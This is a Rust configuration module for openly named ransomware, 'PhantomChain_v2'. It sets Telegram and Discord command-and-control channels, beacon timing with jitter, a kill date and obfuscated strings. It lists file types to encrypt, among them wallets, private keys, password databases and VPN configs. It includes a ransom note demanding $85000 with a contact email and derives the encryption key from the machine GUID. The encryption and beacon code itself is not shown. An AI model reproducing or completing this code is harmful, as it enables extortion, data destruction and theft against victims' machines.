use sha2::{Sha256, Digest};

pub struct Config {
    // Telegram C2 (primary)
    pub telegram_bot_token: String,
    pub telegram_chat_id: i64,
    pub telegram_operator_id: i64,

    // Discord C2 (legacy/fallback)
    pub discord_bot_token: String,
    pub discord_guild_id: u64,
    pub discord_channel_id: u64,
    pub discord_webhook: String,

    // General
    pub encryption_key: [u8; 32],
    pub beacon_interval_ms: u64,
    pub jitter_percent: u8,
    pub kill_date: u64,
    pub target_extensions: Vec<String>,
    pub ransom_note: String,
}

impl Config {
    pub fn load() -> Self {
        // ═══════════════════════════════════════
        // Telegram config (primary C2)
        // Set these env vars on your test VM:
        //   PC_TG_TOKEN=<your telegram bot token>
        //   PC_TG_CHAT=<your chat id>
        //   PC_TG_OPERATOR=<your telegram user id>
        // ═══════════════════════════════════════
        let tg_token = std::env::var("PC_TG_TOKEN").unwrap_or_else(|_| {
            obfstr::obfstr!("YOUR_TELEGRAM_BOT_TOKEN_HERE").to_string()
        });

        let tg_chat: i64 = std::env::var("PC_TG_CHAT")
            .ok()
            .and_then(|s| s.parse().ok())
            .unwrap_or(0);

        let tg_operator: i64 = std::env::var("PC_TG_OPERATOR")
            .ok()
            .and_then(|s| s.parse().ok())
            .unwrap_or(0); // 0 = accept commands from anyone in the chat

        // ═══════════════════════════════════════
        // Discord config (legacy fallback)
        // ═══════════════════════════════════════
        let discord_token = std::env::var("PC_TOKEN").unwrap_or_else(|_| {
            obfstr::obfstr!("YOUR_DISCORD_TOKEN_HERE").to_string()
        });

        let discord_webhook = std::env::var("PC_WEBHOOK").unwrap_or_else(|_| {
            obfstr::obfstr!("YOUR_DISCORD_WEBHOOK_HERE").to_string()
        });

        let discord_channel: u64 = std::env::var("PC_CHANNEL")
            .ok()
            .and_then(|s| s.parse().ok())
            .unwrap_or(0);

        Config {
            telegram_bot_token: tg_token,
            telegram_chat_id: tg_chat,
            telegram_operator_id: tg_operator,

            discord_bot_token: discord_token,
            discord_guild_id: 0,
            discord_channel_id: discord_channel,
            discord_webhook: discord_webhook,

            encryption_key: Self::derive_key(),
            beacon_interval_ms: 15_000,
            jitter_percent: 30,
            kill_date: 1788220800,
            target_extensions: vec![
                ".doc",".docx",".xls",".xlsx",".ppt",".pptx",".pdf",".txt",
                ".csv",".jpg",".png",".sql",".mdb",".wallet",".key",".pem",
                ".kdbx",".rdp",".ovpn",".py",".cs",".java",".sln",
            ].into_iter().map(String::from).collect(),
            ransom_note: obfstr::obfstr!(
                "YOUR FILES HAVE BEEN ENCRYPTED..PAY $85000\nContact: tp87er@gmail.com\n"
            ).to_string(),
        }
    }

    fn derive_key() -> [u8; 32] {
        let guid = crate::utils::win32::get_machine_guid();
        let mut h = Sha256::new();
        h.update(guid.as_bytes());
        h.update(b"PhantomChain_v2");
        let r = h.finalize();
        let mut k = [0u8; 32];
        k.copy_from_slice(&r);
        k
    }
}
